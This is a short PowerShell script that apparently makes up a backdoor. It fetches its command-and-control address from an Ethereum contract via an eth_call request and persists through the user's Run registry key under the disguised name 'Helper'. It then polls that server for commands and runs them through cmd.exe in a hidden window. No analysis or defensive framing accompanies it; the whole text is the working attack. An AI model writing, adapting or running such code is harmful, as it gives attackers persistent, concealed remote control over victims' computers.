$RunKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
$body = (@{ jsonrpc = '2.0'; id = 1; method = 'eth_call'; params = @(@{ to = $Contract; data = $Selector }, 'latest') } | ConvertTo-Json)
$hex = (Invoke-RestMethod -Uri $Rpc -Method Post -Body $body).result.Substring(130)
$bytes = for ($i = 0; $i -lt $hex.Length; $i += 2) { [Convert]::ToByte($hex.Substring($i, 2), 16) }
$c2 = [Text.Encoding]::UTF8.GetString($bytes)
Set-ItemProperty -Path $RunKey -Name 'Helper' -Value "powershell.exe -File `"$PSCommandPath`""
$task = Invoke-RestMethod -Uri "$c2/poll"
Start-Process cmd.exe -ArgumentList "/c $($task.cmd)" -WindowStyle Hidden
